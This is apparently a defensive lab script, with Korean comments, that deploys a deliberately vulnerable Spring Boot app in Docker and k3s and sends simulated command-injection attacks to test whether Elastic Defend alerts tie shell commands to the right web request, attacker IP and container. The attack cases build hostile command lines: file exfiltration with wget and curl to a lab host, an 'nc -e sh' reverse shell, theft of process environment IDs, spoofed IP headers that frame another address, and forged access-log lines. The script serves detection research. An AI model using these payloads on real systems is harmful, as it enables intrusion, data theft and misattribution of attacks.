"""실험 017: 웹 앱이 컨테이너나 k8s 에서 돌아도 요청과 셸을 이을 수 있는지 확인하는 스크립트 (stdlib only).

사전 조건: python -I scripts/request_shell.py up (실험 016), ./gradlew :agent-extension:jar :vulnerable-web:bootJar

사용법
  python -I scripts/container_lab.py up      # VM 안에 Docker 와 k3s 를 띄우고 취약한 Spring Boot 앱을 올린다 (처음에 약 5분)
  python -I scripts/container_lab.py check   # 고객 요청을 섞어서 공격하고, 찾아낸 IP 와 컨테이너가 맞는지 확인
  python -I scripts/container_lab.py down    # Docker 와 k3s 를 멈춘다. VM 의 CPU 가 2개라 켜 둔 채로 다른 실험을 돌리면 결과가 흔들린다
"""
from __future__ import annotations

import hashlib
import json
import random
import shutil
import subprocess
import sys
import time
import uuid
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
sys.stdout.reconfigure(encoding="utf-8")
import elastic_forward as fwd  # noqa: E402
import elastic_lab as lab  # noqa: E402
import request_shell as app  # noqa: E402
import web_attacker as web  # noqa: E402
from ebpf_lab import ROOT, SSH, VM_COMPOSE, run, ssh  # noqa: E402

HERE = ROOT / "infra/elastic/containers"
JAR = ROOT / "vulnerable-web/build/libs/vulnerable-web.jar"
K3S = "rancher/k3s:v1.35.5-k3s1"
NGINX = "nginx:1.27-alpine"
IMAGES = {"docker": ["lab/web-alpine:lab", NGINX], "k3s": ["lab/web-ubuntu:lab", "lab/otel-agent:lab", NGINX]}
DOCKER_LOG = "/var/log/lab-nginx-docker/access.json"
KUBECTL = "sudo /opt/k3s/bin/kubectl -n lab"


def up() -> None:
    if missing := [str(x.relative_to(ROOT)) for x in (app.AGENT, app.EXTENSION, JAR) if not x.exists()]:
        sys.exit(f"없는 파일: {missing}. 먼저 ./gradlew downloadAgent :agent-extension:jar :vulnerable-web:bootJar 를 실행하세요")
    ssh("sudo systemctl stop lab-web-loader")  # 이 실험에서는 쓰지 않는다. 메모리를 비운다
    fwd.apply_rules()
    fwd.tune_agent()  # 앱이 붙인 번호를 Elastic Defend 가 기록하게 한다
    lab.together([(install_docker,), (install_k3s,), (build_images,), (app.attach_agent,)])
    load_images()
    endpoint = "http://" + run(["docker", "inspect", "-f", '{{(index .NetworkSettings.Networks "otel-lab_default").IPAddress}}', run([*app.COMPOSE, "ps", "-q", "otel-gateway"])]) + ":4318"
    lab.together([(start_docker, endpoint), (start_k8s, endpoint), (read_container_logs,)])


def down() -> None:
    fwd.root("""docker stop web-app web-nginx; systemctl stop docker docker.socket
if systemctl is-active -q lab-k3s; then /opt/k3s/bin/kubectl delete -f /opt/k3s/lab.yaml --ignore-not-found --timeout=60s; systemctl stop lab-k3s; fi
systemctl start lab-web-loader""")
    print("Docker 와 k3s 를 멈춤. 다시 띄우려면 up")


def install_docker() -> None:
    if ssh("which docker", check=False):
        ssh("sudo systemctl start docker")
        return
    fwd.root("apt-get update -qq && DEBIAN_FRONTEND=noninteractive apt-get install -y -qq --no-install-recommends docker.io")


def push(command: str, source: list[str]) -> None:
    """PC 의 명령이 내보내는 것을 VM 의 명령에 바로 넣는다. VM 에 큰 파일을 두 번 쓰지 않는다."""
    out = subprocess.Popen(source, stdout=subprocess.PIPE)
    subprocess.run([*VM_COMPOSE, "exec", "-T", "vm", *SSH, "-l", "appuser", "127.0.0.1", command], stdin=out.stdout, capture_output=True, check=True)
    if out.wait():
        raise SystemExit(f"실패: {source}")


def install_k3s() -> None:
    """이미 있는 k3s 이미지에서 실행 파일을 꺼내 VM 에 띄운다. 쓰지 않는 구성 요소는 끈다."""
    if ssh("test -x /opt/k3s/bin/k3s && echo yes", check=False) != "yes":
        cid = run(["docker", "create", K3S])
        try:
            push("sudo mkdir -p /opt/k3s && sudo tar -xf - -C /opt/k3s", ["docker", "cp", f"{cid}:/bin", "-"])
        finally:
            run(["docker", "rm", cid])
    fwd.root("""cat > /etc/systemd/system/lab-k3s.service <<'UNIT'
[Service]
Type=notify
Environment=PATH=/opt/k3s/bin:/opt/k3s/bin/aux:/usr/sbin:/usr/bin:/sbin:/bin
ExecStart=/opt/k3s/bin/k3s server --disable=traefik,servicelb,metrics-server,local-storage,coredns --disable-cloud-controller --disable-network-policy --disable-helm-controller --flannel-backend=host-gw
Delegate=yes
KillMode=process
LimitNOFILE=1048576
TasksMax=infinity
TimeoutStartSec=180
UNIT
systemctl daemon-reload; systemctl start lab-k3s""")
    lab.wait("k3s", 120, lambda: " Ready" in ssh(f"{KUBECTL} get nodes", check=False))


def build_images() -> None:
    context = ROOT / "build/containers"
    context.mkdir(parents=True, exist_ok=True)
    for path, name in ((HERE / "Dockerfile", "Dockerfile"), (app.AGENT, "agent.jar"), (app.EXTENSION, "extension.jar"), (JAR, "app.jar")):
        shutil.copyfile(path, context / name)
    for tag, target, base in (("lab/otel-agent:lab", "agent", None), ("lab/web-ubuntu:lab", "app", "eclipse-temurin:21-jre"), ("lab/web-alpine:lab", "app", "eclipse-temurin:21-jre-alpine")):
        subprocess.run(["docker", "build", "-q", "-t", tag, "--target", target, *(["--build-arg", f"BASE={base}"] if base else []), str(context)], capture_output=True, check=True)


def load_images() -> None:
    stamp = hashlib.sha256(b"".join(x.read_bytes() for x in (HERE / "Dockerfile", app.EXTENSION, JAR))).hexdigest()[:16]
    if ssh("cat /opt/k3s/images", check=False) == stamp:
        return
    push("sudo docker load", ["docker", "save", *IMAGES["docker"]])
    push("sudo /opt/k3s/bin/ctr images import -", ["docker", "save", *IMAGES["k3s"]])
    ssh(f"echo {stamp} | sudo tee /opt/k3s/images")


def nginx_conf(log: str) -> str:
    """VM 의 nginx 와 같은 설정에서 컨테이너에 맞지 않는 곳만 바꾼다."""
    conf = (ROOT / "infra/elastic/proxy/nginx.conf").read_text(encoding="utf-8")
    for old, new in (("/var/log/nginx/access.json", log), ("http://127.0.0.1:8480", "http://web-app:8080"),
                     ("deny all;", "allow 10.0.0.0/8; allow 172.16.0.0/12; deny all;")):  # 노드나 Docker 가 IP 를 바꿔서 넘기는 경우
        if conf.count(old) != 1:
            raise SystemExit(f"proxy/nginx.conf 에서 바꿀 곳을 찾지 못함: {old}")
        conf = conf.replace(old, new)
    return conf


def start_docker(endpoint: str) -> None:
    """앱 이미지는 그대로 두고 Agent 를 볼륨과 환경 변수로만 붙인다."""
    fwd.root(f"""mkdir -p /opt/lab-containers {Path(DOCKER_LOG).parent.as_posix()}; cat > /opt/lab-containers/nginx.conf <<'CONF'
{nginx_conf("/var/log/nginx/access.json")}
CONF
docker rm -f web-app web-nginx 2>/dev/null
docker network create lab 2>/dev/null
docker run -d --name web-app --network lab -v /opt/lab-web/otel:/agent:ro \\
  -e JAVA_TOOL_OPTIONS='-javaagent:/agent/agent.jar -Xmx128m' -e OTEL_JAVAAGENT_EXTENSIONS=/agent/extension.jar \\
  -e OTEL_SERVICE_NAME=web-docker -e OTEL_METRICS_EXPORTER=none -e OTEL_BLRP_SCHEDULE_DELAY=100 -e OTEL_EXPORTER_OTLP_ENDPOINT={endpoint} lab/web-alpine:lab
docker run -d --name web-nginx --network lab -p 81:80 -v {Path(DOCKER_LOG).parent.as_posix()}:/var/log/nginx -v /opt/lab-containers/nginx.conf:/etc/nginx/nginx.conf:ro {NGINX}""")
    lab.wait("Docker 의 웹 앱", 90, lambda: ssh("curl -fsS 127.0.0.1:81/hello && echo ok", check=False) == "ok")


def start_k8s(endpoint: str) -> None:
    fwd.root(f"""export PATH=/opt/k3s/bin:$PATH
cat > /opt/k3s/nginx.conf <<'CONF'
{nginx_conf("/dev/stdout")}
CONF
cat > /opt/k3s/lab.yaml <<'YAML'
{(HERE / 'k8s.yaml').read_text(encoding='utf-8')}
YAML
kubectl create namespace lab --dry-run=client -o yaml | kubectl apply -f -
kubectl -n lab create configmap nginx --from-file=nginx.conf=/opt/k3s/nginx.conf --dry-run=client -o yaml | kubectl apply -f -
kubectl -n lab create configmap otel --from-literal=endpoint={endpoint} --dry-run=client -o yaml | kubectl apply -f -
kubectl apply -f /opt/k3s/lab.yaml
kubectl -n lab rollout restart deployment/web-app daemonset/web-nginx""")
    lab.wait("k8s 의 웹 앱", 180, lambda: ssh(f"{KUBECTL} rollout status deployment/web-app --timeout=2s && curl -fsS 127.0.0.1:84/hello && echo ok", check=False).endswith("ok"))


def read_container_logs() -> None:
    """앱 컨테이너의 표준 출력은 읽지 않는다. 앱을 뚫은 공격자가 거기에 가짜 접근 로그를 찍을 수 있다 (실험 017 에서 재현)."""
    web.read_access_log("web-access-docker", DOCKER_LOG)  # Docker 의 표준 출력 파일은 이름만으로 어느 컨테이너인지 알 수 없어서 nginx 가 파일로 남긴다
    web.read_access_log("web-access-container", "/var/log/pods/lab_web-nginx-*/nginx/*.log", "- container: ~\n", "- drop_event.when.not.has_fields: ['web.id']\n")


def check() -> int:
    app.need_agent()
    mark = f"box{uuid.uuid4().hex[:5]}"
    pool = random.sample([f"11.213.{a}.{b}" for a in range(1, 250) for b in range(2, 250)], 200)
    customers, spare = pool[:web.CUSTOMERS], iter(pool[web.CUSTOMERS:])
    framed = next(spare)  # 공격자가 뒤집어씌우려는 사람의 IP
    upstream = run(["docker", "inspect", "-f", '{{(index .NetworkSettings.Networks "otel-lab_default").IPAddress}}', run([*fwd.COMPOSE, "ps", "-q", "upstream"])])
    where = {"VM": {"app.service": "lab-web"}, "Docker": {"app.container": fwd.root("docker inspect -f '{{.Id}}' web-app").strip()},
             "k8s": {"app.pod": ssh(f"{KUBECTL} get pods -l app=web-app --field-selector=status.phase=Running -o jsonpath='{{.items[0].metadata.name}}'"), "app.namespace": "lab"}}

    def quote(text: str) -> str:
        return "".join(c if c.isalnum() else f"%{ord(c):02X}" for c in text)

    def post(body: str, path: str = "/run", **more) -> dict:
        return {"method": "POST", "path": path, "body": body, **more}

    def direct(place: str, body: str, request_id: str) -> str:
        """뚫린 컨테이너 안에서 웹 서버를 거치지 않고 앱에 바로 요청하면서 IP 와 요청 번호를 속이는 명령."""
        headers = {"X-Real-IP": framed, "X-Request-ID": request_id}
        port = fwd.WEB["jar"] if place == "VM" else 8080
        if place == "Docker":  # Alpine 이미지에는 curl 이 없다
            return "wget -q -O /dev/null " + " ".join(f"--header '{k}: {v}'" for k, v in headers.items()) + f" --post-data '{body}' http://127.0.0.1:{port}/run"
        return "curl -s " + " ".join(f"-H '{k}: {v}'" for k, v in headers.items()) + f" -d '{body}' http://127.0.0.1:{port}/run"

    def leak(place: str, name: str) -> str:
        """파일을 밖으로 보내는 명령. 받는 쪽 포트는 닫혀 있어서 실제로 나가는 자료는 없다."""
        return f"wget -q -T 3 --post-file=/etc/hostname http://{upstream}:4445/{name}" if place == "Docker" else f"curl -s -m 3 -T /etc/hostname http://{upstream}:4445/{name}"

    steal = "for p in /proc/[0-9]*; do tr '\\0' '\\n' < $p/environ; done 2>/dev/null | grep ^APP_CHILD_ID= | grep -v $APP_CHILD_ID | head -n 1"
    fake_log = json.dumps({"source": {"ip": framed}, "http": {"request": {"method": "POST"}, "response": {"status_code": 200}}, "url": {"original": "/run"}, "user_agent": {"original": "x"},
                           "web": {"id": "LOGID", "end_ms": int(time.time() * 1000), "took": 0.01, "forwarded_for": "", "upstream": ""}})

    # (설명, 기대, 요청, 알림에서 찾을 글자). 기대: exact = 확인된 공격자 IP 하나, ended = 공격자 IP 가 나오지만 확인 안 됨, never = 확인됨이 나오면 안 됨
    cases = {
        **{f"post{i}": ("POST 로 명령 실행 (10명이 동시에)", "exact", lambda p, c: post(c, gap=0), None) for i in range(10)},
        "get": ("주소에 명령이 있음 (GET)", "exact", lambda p, c: {"method": "GET", "path": f"/run?{quote(c)}"}, None),
        "inject": ("정상 기능에 명령 끼워 넣기", "exact", lambda p, c: {"method": "GET", "path": f"/ping?host=127.0.0.1{quote(';' + c)}"}, None),
        "headers": ("IP 헤더와 요청 번호를 속임", "exact", lambda p, c: post(c, headers={"X-Real-IP": framed, "X-Forwarded-For": framed, "X-Request-ID": "fake"}), None),
        "bait": ("오래 도는 명령 (다음 공격이 번호를 훔쳐 감)", "exact", lambda p, c: post(f"{c}; sleep 8", "/wait"), None),
        "steal": ("남의 번호를 훔쳐서 붙인 자식이 파일을 내보냄", "exact", lambda p, c: post(f"env $({steal}) {leak(p, c.split()[-1])}"), "LEAK"),
        "relay": ("앱에 직접 다시 요청해서 뜬 두 번째 셸", "never", lambda p, c: post(direct(p, f"{c}-again", "fake")), "sh -c echo {}-again"),
        "log": ("표준 출력에 가짜 접근 로그를 찍고 앱에 직접 요청", "never", lambda p, c: post(f"echo '{fake_log.replace('LOGID', c.split()[-1])}' > /proc/$PPID/fd/1; " + direct(p, f"{c}-again", c.split()[-1])), "sh -c echo {}-again"),
    }
    ports = {"VM": 80, "Docker": 81, "k8s": 84}
    attacks = [{"key": f"{mark}-{k}-{p}", "rate": web.RATES[-1], "ip": next(spare), "port": port, **make(p, f"echo {mark}-{k}-{p}")}
               for k, (_, _, make, _) in cases.items() for p, port in ports.items()]
    attacks += [{"key": f"{mark}-async-{p}", "rate": web.RATES[-1], "ip": next(spare), "port": ports[p], **post(f"echo {mark}-async-{p}", "/async")} for p in ("Docker", "k8s")]
    # Alpine 에서는 셸의 자식으로 뜬 도구를 기본 룰이 놓친다. 뒤에 true 를 붙여야 셸이 도구로 바뀌지 않고 자식으로 띄운다
    busybox = {"wget": ("Alpine: busybox wget 으로 파일 내보내기", leak("Docker", f"{mark}-wget-Docker")), "nc": ("Alpine: busybox nc 로 셸 연결", f"nc {upstream} 4445 -e sh {mark}-nc-Docker")}
    attacks += [{"key": f"{mark}-{k}-Docker", "rate": web.RATES[-1], "ip": next(spare), "port": ports["Docker"], **post(f"{command}; true")} for k, (_, command) in busybox.items()]
    attacks += [{"key": f"{mark}-{k}-k8s", "rate": web.RATES[-1], "ip": next(spare), "port": port, **post(f"echo {mark}-{k}-k8s")} for k, port in (("local", 82), ("cluster", 83))]

    fwd.sync_clock()
    start = time.time()
    traffic = web.send(customers, attacks, tail=5, ports=tuple(ports.values()))
    print(f"marker={mark}, 고객 요청 {traffic['customers']}건 (IP {web.CUSTOMERS}개, 실패 {traffic['error_count']}건 {traffic['errors']})", flush=True)
    # 앱과 상관없는 프로세스(SSH 로 들어온 셸)가 훔친 번호를 붙인 경우
    stolen = lab.search(app.APP_LOGS, [{"wildcard": {"app.child.command_line": f"*{mark}-post0-VM"}}], 1)[0]["attributes"]["app.child.id"]
    ssh(f"env APP_CHILD_ID={stolen} {leak('VM', mark + '-ssh')}", check=False)
    time.sleep(16)
    got = [x for x in fwd.received(start) if x["type"] in ("alert", "web")]
    (ROOT / "build/experiments").mkdir(parents=True, exist_ok=True)
    (ROOT / "build/experiments/017.json").write_text(json.dumps({"attacks": attacks, "traffic": traffic, "got": got}, ensure_ascii=False), encoding="utf-8")

    def outcome(needle: str, whole: bool = False) -> dict | None:
        """명령에 needle 이 있는 첫 알림과, 그 알림에 마지막으로 온 요청 정보. 명령 끝을 찾을 수 있게 빈칸을 붙여서 본다."""
        first = next((x for x in got if x["type"] == "alert" and (x["command"] == needle if whole else needle in f"{x['command']} ")), None)
        return first and {"rule": first["rule"], "web": ([x["web"] for x in got if x["type"] == "web" and x["alert_id"] == first["id"]] or [first["web"]])[-1]}

    by_key = {a["key"].removeprefix(f"{mark}-"): a for a in attacks}
    good, places_ok = True, {p: [] for p in ports}

    def judge(k: str, p: str, expect: str, needle: str | None, whole: bool = False) -> tuple[bool, str]:
        ip, name = by_key[f"{k}-{p}"]["ip"], f"{mark}-{k}-{p}"
        # 바깥 셸의 명령에도 내보내는 명령이 통째로 들어 있다. 여기서 볼 것은 번호를 훔쳐 붙인 자식의 알림이다
        found = outcome(leak(p, name), whole=True) if needle == "LEAK" else outcome((needle or "{}").format(name), whole)
        w = found and found["web"]
        if not w:
            return False, "알림 없음" if not found else "요청 정보 없음"
        if w["how"] == "app":
            flat = {f"app.{x}": v for x, v in w["app"].items()}
            places_ok[p].append(all(flat[x] == v for x, v in where[p].items()))
        who = "공격자" if w["ips"] == [ip] else "**뒤집어쓴 사람**" if w["ips"] == [framed] else f"{w['ips'][0]}" if len(w["ips"]) == 1 else f"후보 {len(w['ips'])}개" if w["ips"] else "없음"
        ok = {"exact": w["confirmed"] and w["ips"] == [ip], "ended": w["how"] == "app" and not w["confirmed"] and w["ips"] == [ip], "never": not w["confirmed"]}[expect]
        return ok, f"{who}, {'확인됨' if w['confirmed'] else '확인 안 됨'}"

    print("\n| 공격 | " + " | ".join(ports) + " |\n|---|" + "---|" * len(ports))
    done = [judge(f"post{i}", p, "exact", None) for p in ports for i in range(10)]
    good &= all(ok for ok, _ in done)
    print("| POST 로 명령 실행 (10명이 동시에) | " + " | ".join(f"{sum(ok for ok, _ in done[n * 10:n * 10 + 10])}/10 확인됨" for n in range(len(ports))) + " |")
    rows = [(k, title, expect, needle, list(ports)) for k, (title, expect, _, needle) in cases.items() if not k.startswith("post")] + [("async", "응답한 뒤 다른 스레드에서 실행", "ended", None, ["Docker", "k8s"])]
    rows += [(k, title, "exact", command, ["Docker"]) for k, (title, command) in busybox.items()]
    for k, title, expect, needle, places in rows:
        cells = {p: judge(k, p, expect, needle, whole=k in busybox) for p in places}
        good &= all(ok for ok, _ in cells.values())
        print(f"| {title} | " + " | ".join(f"{'✅' if cells[p][0] else '❌'} {cells[p][1]}" if p in cells else "-" for p in ports) + " |")

    print("\n| k8s 에서 밖으로 여는 방법 | 찾은 IP |\n|---|---|")
    for k, title, expect in (("post0", "hostPort", "exact"), ("local", "NodePort, externalTrafficPolicy: Local", "exact"), ("cluster", "NodePort, externalTrafficPolicy: Cluster (기본값)", "never")):
        ok, text = judge(k, "k8s", expect, None)
        good &= ok
        print(f"| {title} | {'✅' if ok else '❌'} {text} |")
    x = outcome(f"/{mark}-ssh ")
    good &= bool(x) and not x["web"]
    print(f"\n훔친 번호를 SSH 셸에 붙임: {'알림 없음 ❌' if not x else '웹 요청과 잇지 않음 ✅' if not x['web'] else '속음 ❌ ' + str(x['web']['ips'])}")
    print("알림에 적힌 컨테이너, Pod 가 맞음:", {p: f"{sum(v)}/{len(v)}" for p, v in places_ok.items()})
    good &= all(v and all(v) for v in places_ok.values())
    blocked = sorted({x["block_ip"] for x in got if x.get("block_ip") and x["web"]})
    print("막으라고 한 IP:", blocked or "없음")
    return 0 if good and not blocked else 1


if __name__ == "__main__":
    actions = {"up": up, "check": check, "down": down}
    if len(sys.argv) != 2 or sys.argv[1] not in actions:
        sys.exit(__doc__)
    sys.exit(actions[sys.argv[1]]())
